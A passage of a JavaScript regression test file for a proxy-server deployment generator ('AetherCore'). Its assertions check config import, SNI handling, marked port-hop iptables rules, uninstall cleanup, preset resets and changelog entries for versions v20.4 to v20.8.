v204OldState.selectedProtocols = v204AllProtos.filter((id) => id !== 'xr-socks5' && id !== 'sb-naive');
v204OldState.features.argo.enabled = true;
v204OldState.features.argo.type = 'fixed';
v204OldState.features.argo.targetProto = 'sb-vmess-ws';
v204OldState.features.argo.port = 8880;
const v204OldCmd = AC.generators.cmdline.generate(v204OldState);
const v204NewState = AC.defaultState();
v204NewState.serverIp = '192.3.247.22';
v204NewState.selectedProtocols = v204AllProtos.slice();
v204NewState.features.argo.enabled = true;
v204NewState.features.argo.type = 'fixed';
v204NewState.features.argo.targetProto = 'xr-vmess-ws';
v204NewState.features.argo.port = 2053;
const v204NewCmd = AC.generators.cmdline.generate(v204NewState);
AC.state = AC.defaultState();
const v204MultiImp = AC.generators.cmdline.importCommand(v204OldCmd + '\n' + v204NewCmd);
assert.ok(v204MultiImp.ok, 'multi-command AC_CFG import must succeed');
assert.equal(AC.state.selectedProtocols.length, v204AllProtos.length, 'multi-command import must restore the newest deployment (18 protocols)');
assert.ok(AC.state.selectedProtocols.includes('xr-socks5'), 'newest deployment must bring back Socks5');
assert.ok(AC.state.selectedProtocols.includes('sb-naive'), 'newest deployment must bring back Naive');
assert.equal(AC.state.features.argo.targetProto, 'xr-vmess-ws', 'multi-command import must restore the newest Argo carrier');
assert.equal(AC.state.features.argo.port, 2053, 'multi-command import must restore the newest Argo port');
AC.state = AC.defaultState();
assert.ok(AC.generators.cmdline.importCommand(v204OldCmd).ok, 'single-command AC_CFG import must still succeed');
assert.equal(AC.state.features.argo.port, 8880, 'a lone old command must still import as itself');
assert.ok(v203Unreleased.includes('反向导入取最后一条命令，aether cmd 找不到时的提示改对 (v20.4)'), 'Unreleased section must record the v20.4 import fix');

// §44 (v20.4, cont): `aether cmd` with no stored command must point at the
// live shell history, not the history file — bash only flushes the file on
// exit, so the file holds the pre-exit deployment while the newest command
// is still only in memory. The old hint (`grep AC_CFG ~/.bash_history`)
// is exactly what pulled the stale command on 2026-12-12 03:02 Taipei.
const v204Cli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
assert.ok(v204Cli.includes('history | grep AC_CFG | grep -v grep | tail -1'), 'aether cmd hint must read the live history, newest line only');
assert.ok(!v204Cli.includes('grep AC_CFG ~/.bash_history'), 'aether cmd hint must not point at the history file any more');

// §45 (v20.5): SB-VMess-WS self-signed SNI must track the certificate.
// Grok re-review of v20.4: sb-vmess-ws declared needsCert false yet
// attached TLS whenever it was not the Argo carrier, and its SNI was
// purely derived — no per-node SNI box like XR-VMess-WS has — so the
// server_name in the inbound and the SNI the clients send were resolved
// by two different expressions in two different files. They happened to
// agree (both fall back to the cert domain, then www.cloudflare.com,
// which is also the self-signed cert SAN), but any override on one side
// could not be expressed on the other. Fix: sb-vmess-ws gets the same
// SNI field XR-VMess-WS has, the inbound server_name now resolves with
// the exact same chain the clients use (card SNI, then cert domain,
// then www.cloudflare.com), and needsCert is true like its Xray sibling
// — the cert.js special case that used to force cert generation for
// this one id is gone. One behaviour note: with needsCert true, a
// deployment whose only TLS node is an Argo-carrier SB-VMess-WS now
// generates a (unused) self-signed cert instead of skipping cert
// generation — the same as XR-VMess-WS already did in that position.
const v205SbProto = AC.getProto('sb-vmess-ws');
assert.strictEqual(v205SbProto.needsCert, true, 'sb-vmess-ws must declare needsCert true: it serves TLS whenever it is not the Argo carrier');
assert.ok((v205SbProto.fields || []).some((f) => f.id === 'sni'), 'sb-vmess-ws must offer a per-node SNI field like XR-VMess-WS');
const v205SbState = AC.defaultState();
v205SbState.serverIp = '203.0.113.10';
v205SbState.features.cert.type = 'selfsign';
v205SbState.selectedProtocols = ['sb-vmess-ws'];
v205SbState.protoConfig = { 'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/sbvm', sni: 'vm.example.com' } };
const v205SbIn = v205SbProto.buildInbound(v205SbState.protoConfig['sb-vmess-ws'], v205SbState);
assert.strictEqual(v205SbIn.tls.server_name, 'vm.example.com', 'SB-VMess-WS inbound server_name must follow the card SNI when set');
const v205SbLink = JSON.parse(AC.base64Decode(v205SbProto.buildLink(v205SbState.protoConfig['sb-vmess-ws'], v205SbState).slice(8)));
assert.strictEqual(v205SbLink.sni, 'vm.example.com', 'SB-VMess-WS link SNI must match the inbound server_name');
assert.strictEqual(v205SbProto.buildClash(v205SbState.protoConfig['sb-vmess-ws'], v205SbState).servername, 'vm.example.com', 'SB-VMess-WS Clash servername must match the inbound server_name');
assert.strictEqual(v205SbProto.buildSingboxClient(v205SbState.protoConfig['sb-vmess-ws'], v205SbState).tls.server_name, 'vm.example.com', 'SB-VMess-WS sing-box server_name must match the inbound server_name');
v205SbState.protoConfig['sb-vmess-ws'].sni = '';
v205SbState.domain = 'node.example.com';
const v205SbInDom = v205SbProto.buildInbound(v205SbState.protoConfig['sb-vmess-ws'], v205SbState);
assert.strictEqual(v205SbInDom.tls.server_name, 'node.example.com', 'SB-VMess-WS inbound server_name must fall back to the cert domain');
assert.strictEqual(JSON.parse(AC.base64Decode(v205SbProto.buildLink(v205SbState.protoConfig['sb-vmess-ws'], v205SbState).slice(8))).sni, 'node.example.com', 'SB-VMess-WS link SNI must fall back to the cert domain too');
v205SbState.domain = '';
const v205SbInBare = v205SbProto.buildInbound(v205SbState.protoConfig['sb-vmess-ws'], v205SbState);
assert.strictEqual(v205SbInBare.tls.server_name, 'www.cloudflare.com', 'SB-VMess-WS inbound server_name must fall back to www.cloudflare.com with no domain');
assert.strictEqual(JSON.parse(AC.base64Decode(v205SbProto.buildLink(v205SbState.protoConfig['sb-vmess-ws'], v205SbState).slice(8))).sni, 'www.cloudflare.com', 'SB-VMess-WS link SNI must fall back to www.cloudflare.com too');
assert.ok(!certSource.includes("id === 'sb-vmess-ws'"), 'cert.js must not carry a sb-vmess-ws special case any more (needsCert covers it)');
assert.ok(v203Unreleased.includes('VMess 加密改回 auto (v20.5)'), 'Unreleased section must record the v20.5 VMess cipher item');
assert.ok(v203Unreleased.includes('SB-VMess-WS 自签 SNI 与证书对齐 (v20.5)'), 'Unreleased section must record the v20.5 SB-VMess-WS self-signed item');

// §46 (v20.5): ChatGPT re-review of v20.4 — five fixes + friendlier 429.
// (1) Port-hop cleanup must only delete rules carrying the aethercore-hop
// mark: the by-port fallback (grep "to:.*:<port>") deleted any other
// service's DNAT rule that forwarded to the same target port (e.g. Hy2
// on 8443) on redeploy, hop-off, or aether del. (2) aether del used to
// remove cloudflared / acme.sh only behind ownership markers — v20.14
// removed the whole marker family, del now deletes everything
// unconditionally (see §59). (3) A local-ZIP deploy must use the ZIP's own server/CLI
// instead of pulling remote main. (4) Switching presets must reset
// feature configs to defaults first. (5) install.sh must define
// log_error before the AC_REF check calls it. (6) The 429 body must say
// to retry shortly and carry retry_after_seconds. No token expiry, no IP
// whitelist — the user rejected both on 2026-12-12 (carrier IPs rotate).
const v205HopSrc = fs.readFileSync(path.join(JS_DIR, 'features/port-hop.js'), 'utf8');
assert.ok(!v205HopSrc.includes('for op in $old_ports'), 'port-hop.js must not carry the by-port fallback loop');
const v205HopState = AC.defaultState();
v205HopState.serverIp = '203.0.113.10';
v205HopState.selectedProtocols = ['sb-hysteria2'];
v205HopState.protoConfig = { 'sb-hysteria2': { port: 8443 } };
v205HopState.features.portHop.enabled = true;
v205HopState.features.portHop.range = '20000-21000';
const v205HopSh = AC.features.portHop.generate(v205HopState);
assert.ok(v205HopSh.includes('aethercore-hop'), 'port-hop cleanup must still delete rules by the aethercore-hop mark');
assert.ok(!v205HopSh.includes('to:.*:'), 'port-hop cleanup must not delete DNAT rules by target port (another service may share the port)');
assert.ok(!v205HopSh.includes('old_ports'), 'port-hop cleanup must not read hop_ports.txt any more');
assert.ok(!v205HopSh.includes('> "${AC_DIR}/hop_ports.txt"'), 'port-hop setup must not write hop_ports.txt any more');
assert.ok(v205HopSh.includes('rm -f "${AC_DIR}/hop_ports.txt"'), 'port-hop cleanup must still clear a stale hop_ports.txt left by older deploys');
const v205Cli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
const v205Del = v205Cli.slice(v205Cli.indexOf('del|uninstall)'), v205Cli.indexOf('[OK] AetherCore 已完整卸载'));
assert.ok(v205Del.includes('aethercore-hop'), 'aether del must still clean marked hop rules');
assert.ok(!v205Del.includes('to:.*:'), 'aether del must not delete DNAT rules by target port either');
assert.ok(!v205Del.includes('old_hops'), 'aether del must not read hop_ports.txt any more');
const v205ArgoSrc = fs.readFileSync(path.join(JS_DIR, 'features/argo.js'), 'utf8');
assert.ok(!v205ArgoSrc.includes('owns-'), 'argo deploy must not write ownership markers');
assert.ok(!certSource.includes('owns-'), 'cert deploy must not write ownership markers');
assert.ok(!v205Del.includes('owns-'), 'del must not guard cloudflared/acme.sh removal behind ownership markers');
assert.ok(v205Del.includes('rm -f /usr/local/bin/cloudflared'), 'del must remove cloudflared unconditionally');
assert.ok(v205Del.includes('rm -rf "$HOME/.acme.sh"'), 'del must remove the acme.sh install unconditionally');
const v205SubSrvSrc = fs.readFileSync(path.join(JS_DIR, 'generators/sub-server.js'), 'utf8');
assert.ok(v205SubSrvSrc.includes('AC_LOCAL_SOURCE'), 'deploy script must use the local ZIP server/CLI when AC_LOCAL_SOURCE points at it');
assert.ok(v205SubSrvSrc.includes('source_mode'), 'deploy script must respect a local source_mode instead of pulling remote main');
assert.ok(v205SubSrvSrc.includes('RAW_SRV='), 'deploy script must still pull server/CLI from the remote repo in remote mode');
const v205SubState = AC.defaultState();
v205SubState.serverIp = '203.0.113.10';
v205SubState.selectedProtocols = ['xr-vless-reality'];
v205SubState.protoConfig = { 'xr-vless-reality': { port: 443 } };
v205SubState.features.sub.enabled = true;
const v205SubSh = AC.generators.subServer.generate(v205SubState, ['vless://test'], 'clash: test', '{"outbounds":[]}');
assert.ok(v205SubSh.includes('retry_after_seconds'), '429 body must carry retry_after_seconds');
assert.ok(v205SubSh.includes('Please wait a moment and try again'), '429 hint must tell the client to retry shortly');
assert.ok(v205SubSh.includes('AC_LOCAL_SOURCE'), 'generated deploy script must carry the local-source branch');
assert.ok(v205SubSh.includes('if [ "$(cat /etc/aethercore/source_mode 2>/dev/null)" = "local" ]'), 'generated deploy script must keep a local box off remote main');
const v205Install = fs.readFileSync(path.join(ROOT, 'install.sh'), 'utf8');
assert.ok(v205Install.indexOf('log_error()') < v205Install.indexOf('|| log_error "AC_REF'), 'log_error must be defined before the AC_REF check calls it');
assert.ok(v205Install.includes('source_mode') && v205Install.includes('AC_FORCE_REMOTE'), 'install.sh must keep a local box on its own server/CLI instead of overwriting from remote');
const v205PresetState = AC.defaultState();
v205PresetState.serverIp = '203.0.113.10';
v205PresetState.domain = 'node.example.com';
v205PresetState.features.argo.enabled = true;
v205PresetState.features.argo.type = 'fixed';
v205PresetState.features.argo.domain = 'sp.example.com';
v205PresetState.features.argo.token = 'eyJtesttoken12345678901234567890';
v205PresetState.features.warp.enabled = true;
v205PresetState.features.warp.mode = 'custom';
v205PresetState.features.warp.customDomains = 'example.com';
AC.state = v205PresetState;
AC.applyPreset('stealth');
assert.strictEqual(AC.state.features.argo.enabled, false, 'stealth preset must turn Argo off');
assert.strictEqual(AC.state.features.argo.domain, '', 'switching presets must drop the old Argo fixed domain');
assert.strictEqual(AC.state.features.argo.token, '', 'switching presets must drop the old Argo token');
assert.strictEqual(AC.state.features.argo.type, 'temp', 'switching presets must reset the Argo type to default');
assert.strictEqual(AC.state.features.warp.enabled, false, 'stealth preset must turn WARP off');
assert.strictEqual(AC.state.features.warp.mode, 'selective', 'switching presets must reset the WARP mode to default');
assert.strictEqual(AC.state.features.warp.customDomains, '', 'switching presets must drop old WARP custom domains');
assert.strictEqual(AC.state.serverIp, '203.0.113.10', 'switching presets must keep the VPS IP');
assert.strictEqual(AC.state.domain, 'node.example.com', 'switching presets must keep the domain');
assert.equal(AC.validate(AC.state).errors.length, 0, 'stealth preset after reset must still validate');
assert.ok(v203Unreleased.includes('端口跳跃清理只删带标记的规则 (v20.5)'), 'Unreleased section must record the v20.5 port-hop cleanup item');
assert.ok(v203Unreleased.includes('aether del 只删自己装的 cloudflared 与 acme.sh (v20.5)'), 'Unreleased section must record the v20.5 del ownership item');
assert.ok(v203Unreleased.includes('本地 ZIP 部署不再混用远程 main 的服务端与 CLI (v20.5)'), 'Unreleased section must record the v20.5 local-ZIP item');
assert.ok(v203Unreleased.includes('切预设先重置功能配置 (v20.5)'), 'Unreleased section must record the v20.5 preset reset item');
assert.ok(v203Unreleased.includes('install.sh 错误函数定义移到校验之前 (v20.5)'), 'Unreleased section must record the v20.5 install.sh item');
assert.ok(v203Unreleased.includes('订阅 429 提示更友好 (v20.5)'), 'Unreleased section must record the v20.5 friendlier 429 item');

// §47 (v20.6): ChatGPT's second review of v20.5 — two follow-ups.
// (1) Port-hop creation must not fall back to unmarked rules: v20.5 fixed
// the cleanup side (only marked rules are deleted), but setup still created
// an unmarked DNAT rule when iptables lacked the comment module — a rule
// cleanup can never remove ("creation allows unmarked, cleanup only
// recognizes marked"). Creation now only inserts marked rules and warns
// clearly when the marked insert fails. (2) apply_cfg.py must close its
// JSON files: the four json.load(open(...)) sites are now with open(...).
const v206HopSh = AC.features.portHop.generate(v205HopState);
const v206DnatLines = v206HopSh.split('\n').filter(function(l) { return l.indexOf('-j DNAT') !== -1; });
assert.ok(v206DnatLines.length > 0, 'port-hop setup must still emit DNAT rules');
assert.ok(v206DnatLines.every(function(l) { return l.indexOf('-m comment --comment aethercore-hop') !== -1; }), 'every DNAT rule port-hop creates must carry the aethercore-hop mark (unmarked rules can never be cleaned)');
assert.ok(!v206HopSh.includes('|| iptables -t nat -I PREROUTING'), 'port-hop setup must not fall back to an unmarked iptables insert');
assert.ok(!v206HopSh.includes('|| ip6tables -t nat -I PREROUTING'), 'port-hop setup must not fall back to an unmarked ip6tables insert');
assert.ok(v206HopSh.includes('log_warn "UDP DNAT'), 'a failed marked DNAT insert must warn clearly instead of silently leaving an unmarked rule');
assert.ok(!v205HopSrc.includes('|| iptables -t nat -I PREROUTING -p udp'), 'port-hop.js must not carry the unmarked creation fallback');
const v206CfgSrc = fs.readFileSync(path.join(ROOT, 'server/apply_cfg.py'), 'utf8');
assert.ok(!v206CfgSrc.includes('json.load(open('), 'apply_cfg.py must not read JSON through an unclosed open() any more');
assert.ok(v206CfgSrc.includes('with open(raw_path, encoding="utf-8") as f:'), 'raw_cfg.json must be read with a closing with block');
assert.ok(v206CfgSrc.includes('with open(vars_path, encoding="utf-8") as f:'), 'sub vars.json must be read with a closing with block');
assert.ok(v203Unreleased.includes('端口跳跃创建不再留无标记规则 (v20.6)'), 'Unreleased section must record the v20.6 port-hop creation item');
assert.ok(v203Unreleased.includes('apply_cfg.py 读 JSON 文件改 with open (v20.6)'), 'Unreleased section must record the v20.6 file-handle item');

// §48 (v20.7): Gemini read-only review of v20.5 — seven fixes + polish.
// (1) aether update rollback must restore from the backup, not delete it.
// (2) Server APP_RULES must match the frontend WARP tables (gemini 20,
// google 30 + 6 keywords). (3) -checkip needs the same grep criterion
// as -checkhost. (4) XR-Reality leaves the sing-box subscription when
// ML-KEM-768 is on. (5) A failed vlessenc with an XHTTP Vision node
// must fail early with a clear error. (6) Version fetching must not
// use the GitHub API; fallbacks must support vlessenc / AnyTLS.
// (7) A failed WARP registration must also drop warp-probe-in.
// Polish: double-paste AC_CFG, port-hop range display, SS-2022 UDP
// validation, utf-8 reads, doc drift, Windows bash -n.
const v207Cli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
assert.ok(!v207Cli.includes('rm -rf "$backup/web-js"'), 'update rollback must not delete the backup before restoring from it');
assert.ok(v207Cli.includes('rm -rf "${AC_HOME}/web/js"; cp -a "$backup/web-js"'), 'update rollback must delete the target dir, then restore the backup');
assert.ok(!v207Cli.includes('api.github.com'), 'aether-cli.sh upgrade must not call the GitHub API for latest versions');
const v207CfgSrc = fs.readFileSync(path.join(ROOT, 'server/apply_cfg.py'), 'utf8');
assert.ok(v207CfgSrc.includes('"alkalimakersuite-pa.clients6.google.com"'), 'server APP_RULES gemini must carry the v20.3 additions');
assert.ok(v207CfgSrc.includes('"gvt0.com"'), 'server APP_RULES google must carry the Play download endpoints');
assert.ok(v207CfgSrc.includes('"gvt", "1e100"'), 'server APP_RULES google keywords must include gvt and 1e100');
assert.ok(v207CfgSrc.includes('with open(raw_path, encoding="utf-8")'), 'raw_cfg.json must be read as utf-8');
assert.ok(v207CfgSrc.includes('with open(vars_path, encoding="utf-8")'), 'sub vars.json must be read as utf-8');
assert.ok(v207CfgSrc.includes('with open(src, encoding="utf-8")'), 'subscription template rendering must read as utf-8');
assert.ok(certSource.includes('-checkip "$VPS_IP" 2>/dev/null | grep -q "does match certificate"'), 'self-signed reuse check must judge -checkip by its output, not its exit code');
const v207XrReality = AC.getProto('xr-vless-reality');
const v207MlkemState = AC.defaultState();
v207MlkemState.serverIp = '203.0.113.10';
v207MlkemState.mlkem768 = true;
v207MlkemState.selectedProtocols = ['xr-vless-reality'];
v207MlkemState.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
assert.strictEqual(v207XrReality.buildSingboxClient(v207MlkemState.protoConfig['xr-vless-reality'], v207MlkemState), null, 'XR-Reality must not appear in the sing-box subscription while ML-KEM-768 is on (sing-box cannot do VLESS Encryption)');
v207MlkemState.mlkem768 = false;
assert.ok(v207XrReality.buildSingboxClient(v207MlkemState.protoConfig['xr-vless-reality'], v207MlkemState), 'XR-Reality must still appear in the sing-box subscription with ML-KEM-768 off');
const v207VisionState = AC.defaultState();
v207VisionState.serverIp = '203.0.113.10';
v207VisionState.selectedProtocols = ['xr-xhttp-tls'];
v207VisionState.protoConfig = { 'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '', vision: 'vision' } };
v207VisionState.features.cert.type = 'selfsign';
AC.state = v207VisionState;
const v207VisionSh = AC.generators.bash.generate(AC.state);
assert.ok(v207VisionSh.includes('Xray lacks ML-KEM-768 (vlessenc) but an XHTTP Vision node is selected'), 'deploy script must fail early and clearly when vlessenc fails with an XHTTP Vision node');
const v207PlainState = AC.defaultState();
v207PlainState.serverIp = '203.0.113.10';
v207PlainState.selectedProtocols = ['xr-vless-reality'];
v207PlainState.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
v207PlainState.features.cert.type = 'selfsign';
AC.state = v207PlainState;
const v207PlainSh = AC.generators.bash.generate(AC.state);
assert.ok(!v207PlainSh.includes('Xray lacks ML-KEM-768'), 'a deployment with no XHTTP Vision node must not carry the early vlessenc error');
const v207KernelSrc = fs.readFileSync(path.join(JS_DIR, 'features/kernel.js'), 'utf8');
assert.ok(!v207KernelSrc.includes('api.github.com'), 'kernel.js must not call the GitHub API for latest versions');
assert.ok(v207KernelSrc.includes('releases/latest') && v207KernelSrc.includes('url_effective'), 'kernel.js must resolve latest versions through the GitHub web redirect');
assert.ok(v207KernelSrc.includes('ver="v26.11.9"'), 'Xray fallback must be a version with vlessenc support');
assert.ok(v207KernelSrc.includes('ver="1.14.9"'), 'sing-box fallback must be a version with AnyTLS support');
const v207WarpSrc = fs.readFileSync(path.join(JS_DIR, 'features/warp.js'), 'utf8');
assert.ok(!v207WarpSrc.includes('api.github.com'), 'warp.js must not call the GitHub API for the wgcf version');
if (BASH) {
  const v207Sed = spawnSync(BASH.cmd, [...BASH.args.slice(0, -1), '-c', 'printf %s "https://github.com/XTLS/Xray-core/releases/tag/v26.11.9" | sed -n \'s#.*/tag/\\(v[0-9][^/]*\\)$#\\1#p\''], { encoding: 'utf8' });
  assert.strictEqual((v207Sed.stdout || '').trim(), 'v26.11.9', 'the redirect tag extraction must pull v26.11.9 from a tag URL');
  const v207SedSb = spawnSync(BASH.cmd, [...BASH.args.slice(0, -1), '-c', 'printf %s "https://github.com/SagerNet/sing-box/releases/tag/v1.14.9" | sed -n \'s#.*/tag/v\\([0-9][^/]*\\)$#\\1#p\''], { encoding: 'utf8' });
  assert.strictEqual((v207SedSb.stdout || '').trim(), '1.14.9', 'the redirect tag extraction must pull 1.14.9 from a sing-box tag URL');
}
const v207WarpState = AC.defaultState();
v207WarpState.serverIp = '203.0.113.10';
v207WarpState.selectedProtocols = ['xr-vless-reality', 'sb-vless-reality'];
v207WarpState.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' },
  'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' }
};
v207WarpState.features.warp.enabled = true;
v207WarpState.features.warp.mode = 'selective';
v207WarpState.features.warp.apps = ['openai'];
v207WarpState.features.cert.type = 'selfsign';
AC.state = v207WarpState;
const v207WarpSh = AC.generators.bash.generate(AC.state);
const v207ProbeDrop = 'cfg["inbounds"] = [ib for ib in cfg.get("inbounds", []) if ib.get("tag") != "warp-probe-in"]';
assert.strictEqual(v207WarpSh.split(v207ProbeDrop).length - 1, 2, 'both the Xray and the sing-box WARP fallback must drop warp-probe-in when warp.json is missing');
// Double-paste: a second full AC_CFG import (another server) must win.
const v207StateA = AC.defaultState();
v207StateA.serverIp = '192.0.2.1';
v207StateA.domain = 'a.example.com';
v207StateA.selectedProtocols = ['xr-xhttp-tls'];
v207StateA.protoConfig = { 'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '', vision: 'vision' } };
const v207CmdA = AC.generators.cmdline.generate(v207StateA);
const v207StateB = AC.defaultState();
v207StateB.serverIp = '192.0.2.2';
v207StateB.domain = 'b.example.com';
v207StateB.selectedProtocols = ['xr-xhttp-tls'];
v207StateB.protoConfig = { 'xr-xhttp-tls': { port: 8445, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: '' } };
const v207CmdB = AC.generators.cmdline.generate(v207StateB);
AC.state = AC.defaultState();
assert.ok(AC.generators.cmdline.importCommand(v207CmdA).ok, 'first AC_CFG import must succeed');
assert.strictEqual(AC.state.serverIp, '192.0.2.1', 'first import must restore server A');
assert.strictEqual(AC.state.protoConfig['xr-xhttp-tls'].vision, 'vision', 'first import must restore the Vision档');
assert.ok(AC.generators.cmdline.importCommand(v207CmdB).ok, 'second AC_CFG import must succeed');
assert.strictEqual(AC.state.serverIp, '192.0.2.2', 'second import must replace the server IP with server B');
assert.strictEqual(AC.state.domain, 'b.example.com', 'second import must replace the domain with server B');
assert.strictEqual(AC.state.protoConfig['xr-xhttp-tls'].port, 8445, 'second import must replace the port with server B');
assert.strictEqual(AC.state.protoConfig['xr-xhttp-tls'].vision, '', 'second import must drop the old Vision档 leftover');
AC.state.serverIp = '192.0.2.99';
assert.ok(AC.generators.cmdline.importCommand(v207CmdB).ok, 'third AC_CFG import must succeed');
assert.strictEqual(AC.state.serverIp, '192.0.2.99', 'a hand-edited IP must survive the next import');
assert.strictEqual(AC.state.domain, 'b.example.com', 'other imported fields must still follow the new package');
AC.state = AC.defaultState();
AC.state.serverIp = '192.0.2.99';
assert.ok(AC.generators.cmdline.importCommand(v207CmdB).ok, 'first import onto a hand-filled page must succeed');
assert.strictEqual(AC.state.serverIp, '192.0.2.99', 'a hand-filled IP must win over the payload on a first import');
assert.strictEqual(AC.state.domain, 'b.example.com', 'blank page fields must still be filled from the payload');
// Port-hop cards must show the per-protocol sub-range, not the total.
const v207HopState = AC.defaultState();
v207HopState.serverIp = '203.0.113.10';
v207HopState.selectedProtocols = ['sb-hysteria2', 'sb-tuic', 'xr-xhttp-udp'];
v207HopState.features.portHop.enabled = true;
v207HopState.features.portHop.range = '20000-21000';
assert.strictEqual(AC.features.portHop.rangeFor(v207HopState, 'sb-hysteria2'), '20000-20332', 'Hy2 card must show its own hop sub-range, not the total range');
assert.strictEqual(AC.features.portHop.rangeFor(v207HopState, 'sb-tuic'), '20333-20665', 'TUIC card must show its own hop sub-range');
assert.strictEqual(AC.features.portHop.rangeFor(v207HopState, 'xr-xhttp-udp'), '20666-21000', 'XHTTP-UDP card must show its own hop sub-range');
const v207UiSrc = fs.readFileSync(path.join(JS_DIR, 'ui.js'), 'utf8');
assert.ok(v207UiSrc.includes('rangeFor(AetherCore.state, id)'), 'Step-4 cards must render the per-protocol hop range');
// SS-2022 listens UDP too, so a hop range over its port must be flagged.
const v207SsState = AC.defaultState();
v207SsState.serverIp = '203.0.113.10';
v207SsState.selectedProtocols = ['xr-ss2022', 'sb-hysteria2'];
v207SsState.protoConfig = { 'xr-ss2022': { port: 20050, method: '2022-blake3-aes-128-gcm', password: 'dGVzdHBhc3N3b3Jk' }, 'sb-hysteria2': { port: 8443 } };
v207SsState.features.portHop.enabled = true;
v207SsState.features.portHop.range = '20000-21000';
assert.ok(AC.validate(v207SsState).errors.some(function(e) { return e.indexOf('20050') !== -1; }), 'a hop range covering the SS-2022 port must be flagged (SS-2022 listens UDP too)');
const v207ValSrc = fs.readFileSync(path.join(JS_DIR, 'validator.js'), 'utf8');
assert.ok(v207ValSrc.includes('Hysteria2 / TUIC / XHTTP-UDP'), 'the hop warning must name XHTTP-UDP alongside Hy2 and TUIC');
assert.strictEqual(AC.getProto('xr-ss2022').listensUdp, true, 'XR SS-2022 must declare that it listens on UDP');
assert.strictEqual(AC.getProto('sb-ss2022').listensUdp, true, 'SB SS-2022 must declare that it listens on UDP');
// Encoding + docs + bash resolution.
const v207SubSrvSrc = fs.readFileSync(path.join(JS_DIR, 'generators/sub-server.js'), 'utf8');
assert.ok(v207SubSrvSrc.includes('open(src, encoding="utf-8")'), 'subscription template reads must declare utf-8');
const v207BashSrc = fs.readFileSync(path.join(JS_DIR, 'generators/bash.js'), 'utf8');
assert.ok(v207BashSrc.includes('open("/etc/aethercore/xray.json.tpl", encoding="utf-8")'), 'xray template reads must declare utf-8');
assert.ok(v207BashSrc.includes('open("/etc/aethercore/sing-box.json.tpl", encoding="utf-8")'), 'sing-box template reads must declare utf-8');
const v207Readme = fs.readFileSync(path.join(ROOT, 'README.md'), 'utf8');
assert.ok(!v207Readme.includes('ipv6_only'), 'README must not describe the removed ipv6_only mode');
assert.ok(!v207Readme.includes('96-bit'), 'README must not describe a 96-bit token');
assert.ok(!v207Readme.includes('VLESS+XHTTP+TCP/CDN/Argo'), 'README must not list the renamed XHTTP protocol');
assert.ok(v207Readme.includes('prefer_ipv6'), 'README must describe the Gemini prefer_ipv6 resolution');
assert.ok(v207Readme.includes('192-bit'), 'README must describe the 192-bit token');
const v207Hardening = fs.readFileSync(path.join(ROOT, 'HARDENING-NOTES.md'), 'utf8');
assert.ok(!v207Hardening.includes('96-bit'), 'HARDENING-NOTES must not describe a 96-bit token');
assert.ok(v207Hardening.includes('192-bit'), 'HARDENING-NOTES must describe the 192-bit token');
const v207VerifySrc = fs.readFileSync(path.join(ROOT, 'tests/verify.mjs'), 'utf8');
assert.ok(v207VerifySrc.includes('AETHER_BASH'), 'the test suite must honour an AETHER_BASH override');
assert.ok(v207VerifySrc.includes('resolveBash'), 'the test suite must resolve bash (Git Bash / WSL) instead of assuming plain bash');
const v207Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(v207Index.includes('?v=1.5.37'), 'wizard cache stamp must be ?v=1.5.37');
assert.ok(!v207Index.includes('?v=1.5.22'), 'no stale ?v=1.5.22 reference may remain');
assert.ok(v203Unreleased.includes('aether update 回滚不再删自己的备份 (v20.7)'), 'Unreleased section must record the v20.7 rollback item');
assert.ok(v203Unreleased.includes('服务端 APP_RULES 与前端 WARP 域名表对齐 (v20.7)'), 'Unreleased section must record the v20.7 APP_RULES item');
assert.ok(v203Unreleased.includes('自签证书复用检查 -checkip 补 grep 判据 (v20.7)'), 'Unreleased section must record the v20.7 checkip item');
assert.ok(v203Unreleased.includes('ML-KEM 开着时 XR-Reality 不再进 sing-box 订阅 (v20.7)'), 'Unreleased section must record the v20.7 XR-Reality item');
assert.ok(v203Unreleased.includes('vlessenc 失败 + XHTTP Vision 节点时早报错、不等 xray run -test (v20.7)'), 'Unreleased section must record the v20.7 vlessenc item');
assert.ok(v203Unreleased.includes('取最新内核版本不再走 GitHub API，兜底版本升到已验证基线 (v20.7)'), 'Unreleased section must record the v20.7 version-fetch item');
assert.ok(v203Unreleased.includes('WARP 注册失败回退时 warp-probe-in 也一并移除 (v20.7)'), 'Unreleased section must record the v20.7 probe-in item');
assert.ok(v203Unreleased.includes('第二次粘贴 AC_CFG 不再被第一次的导入挡住 (v20.7)'), 'Unreleased section must record the v20.7 double-paste item');
assert.ok(v203Unreleased.includes('SS-2022 端口跳跃校验补 UDP 监听，提示补 XHTTP-UDP (v20.7)'), 'Unreleased section must record the v20.7 SS-2022 item');
assert.ok(v203Unreleased.includes('Windows 下 bash -n 自动找 Git Bash / WSL (v20.7)'), 'Unreleased section must record the v20.7 Windows bash item');

// §49 (v20.8): browser click-through audit of v20.7 — flow fixed to
// Vision + three minor fixes. (1) VLESS Reality flow is fixed to
// xtls-rprx-vision: the dropdown no longer offers an empty ("none")
// option, and a stale empty flow still defaults to Vision. The XHTTP
// Vision档 (vision field, '' = off) is a different toggle and is
// untouched. (2) A Step-4 card's bottom summary must update the
// moment its port changes, not on re-entering the step. (3) VMess
// cards show their cipher, and the SNI box is disabled for an Argo
// carrier (its client SNI is the Argo domain). (4) Switching Argo
// from fixed back to temp must clear the fixed domain/token.
